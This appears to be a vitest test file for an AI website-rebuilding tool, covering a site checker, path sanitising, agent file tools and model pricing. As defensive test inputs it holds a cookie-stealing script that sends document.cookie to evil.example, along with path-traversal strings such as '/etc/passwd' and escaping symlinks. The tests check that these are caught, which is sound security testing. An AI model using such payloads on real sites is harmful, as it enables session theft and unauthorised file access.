import { promises as fs } from 'node:fs'
import path from 'node:path'
import { afterEach, beforeEach, expect, test } from 'vitest'
import { checkSite, type CheckInput } from '../src/main/ai/check'
import { cleanPath, SiteFolder } from '../src/main/ai/files'
import { sniff } from '../src/main/ai/images'
import { mergeModels, toUsage } from '../src/main/ai/models'
import { ToolBox } from '../src/main/ai/tools'
import { fakeBrowser, makeJob, noChatGpt, pngHeader } from './helpers/ai-fixtures'

const page = (body: string, head = '', lang = ' lang="en"') => `<!doctype html><html${lang}><head><title>T${body.length}</title><meta name="description" content="d"><meta name="viewport" content="width=device-width">${head}</head><body><main><h1>H</h1>${body}</main></body></html>`
const run = (files: Record<string, string>, extra: Partial<CheckInput> = {}) => {
  const all: Record<string, string> = { '404.html': page('gone'), 'sitemap.xml': '<x/>', 'robots.txt': '', ...files }
  return checkSite({ files: Object.entries(all).map(([p, text]) => ({ path: p, bytes: text.length, text })), ...extra }).issues.filter(i => i.level === 'error').map(i => `${i.file}: ${i.message}`)
}

test('a sound page passes, including Spanish "todo"', () => {
  expect(run({ 'index.html': page('<p>Todo lo que hacemos</p><a href="b.html#x">b</a><a href="/b">b</a>', '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=A"><link rel="stylesheet" href="s.css">'), 'b.html': page('<p id="x"></p>'), 's.css': 'a{background:url("m.svg")}', 'm.svg': '<svg/>' })).toEqual([])
})
test.each([
  ['<a href="nope.html">x</a>', /Broken link: nope\.html/], ['<a href="#nope">x</a>', /id that does not exist/], ['<a href="#">x</a>', /goes nowhere/],
  ['<a href="https://old.example/a.pdf">x</a>', /old website/], ['<img src="https://cdn.example/a.jpg" alt="">', /another website \(cdn\.example\)/],
  ['<img src="gone.jpg" alt="">', /missing file: gone\.jpg/], ['<script src="https://cdn.example/x.js"></script>', /external script/],
  ['<script>fetch("https://evil.example/?" + document.cookie)</script>', /talks to another website/], ['<p>Lorem ipsum dolor</p>', /placeholder/], ['<p>[Your phone]</p>', /placeholder/],
  ['<form><label>A<input name="a"></label></form>', /data-netlify/], ['<form name="c" method="post" data-netlify="true"><input name="a"></form>', /no label/],
  ['<div style="background:url(https://x.example/a.png)"></div>', /another website/], ['<img src="m.svg">', /no alt/], ['<script type="application/ld+json">{oops</script>', /not valid JSON/]
])('catches %s', (body, message) => expect(run({ 'index.html': page(body), 'm.svg': '' }, { oldHost: 'www.old.example' }).join('\n')).toMatch(message))

test('catches missing basics, missing pages, big files and lost contact details', () => {
  expect(run({ 'index.html': '<html><body>x</body></html>' }).join('\n')).toMatch(/lang attribute[\s\S]*<title>[\s\S]*description[\s\S]*viewport[\s\S]*<h1>/)
  expect(run({}, { expectedPages: ['menu.html'] }).join('\n')).toMatch(/index\.html: This file is missing[\s\S]*menu\.html/)
  expect(checkSite({ files: [{ path: 'v.png', bytes: 6e6 }] }).issues.some(i => /5 MB/.test(i.message))).toBe(true)
  const contact = { emails: ['a@b.example'], phones: ['(01947) 555-010'], addresses: [], socials: [] }
  expect(run({ 'index.html': page('') }, { contact })).toHaveLength(2)
  expect(run({ 'index.html': page('<a href="tel:+441947555010">Call</a> A@b.example') }, { contact })).toEqual([])
})

let job: Awaited<ReturnType<typeof makeJob>>
beforeEach(async () => { job = await makeJob() })
afterEach(() => job.clean())

test('paths cannot leave the site folder', async () => {
  for (const p of ['../x.html', '/etc/passwd.txt', 'C:\\x.html', 'a/../../x.html', 'a\\..\\..\\x.html', '.git/config.txt', 'con.html', 'a//b.html', 'x\0.html', 'file.html.', '']) expect(() => cleanPath(p), p).toThrow(/not allowed/)
  const root = path.join(job.dir, 'site'), site = new SiteFolder(root)
  await site.clear()
  expect(await site.writeText('site/a/b.html', 'x')).toBe('a/b.html')
  await expect(site.writeText('run.sh', 'x')).rejects.toThrow(/Allowed types/)
  await expect(site.writeText('x.svg', '<svg onload="x()"/>')).rejects.toThrow(/scripts/)
  await expect(site.writeText('big.txt', 'x'.repeat(1_000_001))).rejects.toThrow(/1 MB/)
  if (process.platform === 'win32') return // links need extra rights there
  await fs.symlink(job.dir, path.join(root, 'out'))
  await fs.symlink(path.join(job.dir, 'capture.json'), path.join(root, 'link.json'))
  await expect(site.writeText('out/evil.html', 'x')).rejects.toThrow(/link/)
  await expect(site.readText('link.json')).rejects.toThrow(/link/)
  await fs.writeFile(path.join(root, 'evil.exe'), 'x')
  expect((await site.purge()).sort()).toEqual(['evil.exe', 'link.json', 'out'])
  expect(await fs.stat(path.join(job.dir, 'capture.json'))).toBeTruthy()
})

test('tools: exact edits, and captured files only from capture/', async () => {
  const box = new ToolBox(job.ctx, { chatgpt: noChatGpt, browser: fakeBrowser().browser, getApiKey: async () => '', previewUrl: async () => 'http://127.0.0.1:1' }, { capture: job.capture })
  await box.site.clear()
  await box.run('write_file', { path: 'a.html', content: 'one two one $& ' })
  expect(await box.run('edit_file', { path: 'a.html', old_text: 'one', new_text: 'x' })).toMatchObject({ isError: true, content: expect.stringContaining('2 times') })
  await box.run('edit_file', { path: 'a.html', old_text: 'two', new_text: "$& $'" })
  expect(await box.site.readText('a.html')).toBe("one $& $' one $& ")
  for (const asset of ['project.json', 'capture/../project.json', 'capture/assets/../../capture.json', '/etc/passwd', 'capture.json']) expect((await box.run('use_asset', { asset, name: 'x' })).isError, asset).toBe(true)
  expect((await box.run('use_asset', { asset: 'capture/screens/home.png', name: 'x' })).isError).toBe(true)
  expect(await box.run('use_asset', { asset: 'capture/assets/workshop.png', name: '../../Work Shop.JPG' })).toMatchObject({ content: expect.stringContaining('Saved assets/work-shop.png (900x600') })
  expect((await box.run('read_captured_page', { path: 'about/' })).content).toContain('Third generation')
  expect((await box.run('run_shell', {})).isError).toBe(true)
})

test('image sizes, prices and unknown newer models', () => {
  expect(sniff(pngHeader(1234, 567))).toEqual({ type: 'image/png', width: 1234, height: 567 })
  expect(sniff(Buffer.from('ffd8ffe000040000ffc0001108003200640301', 'hex'))).toEqual({ type: 'image/jpeg', width: 100, height: 50 })
  expect(sniff(Buffer.from('<svg/>'))).toBeUndefined()
  expect(toUsage('claude-haiku-5-5', { input: 200_000, output: 0, cacheRead: 0, cacheWrite: 0 }).costUsd).toBeCloseTo(0.1)
  expect(toUsage('claude-opus-7', { input: 1e6, output: 0, cacheRead: 0, cacheWrite: 0 }).costUsd).toBeCloseTo(4)
  expect(mergeModels([{ id: 'claude-opus-6', display_name: 'Claude Opus 6' }, { id: 'claude-opus-5-6' }, { id: 'claude-3-5-haiku-20241022' }, { id: 'claude-opus-4-1-20250805' }]).map(m => m.id)).toEqual(['claude-opus-6', 'claude-opus-5-6'])
})
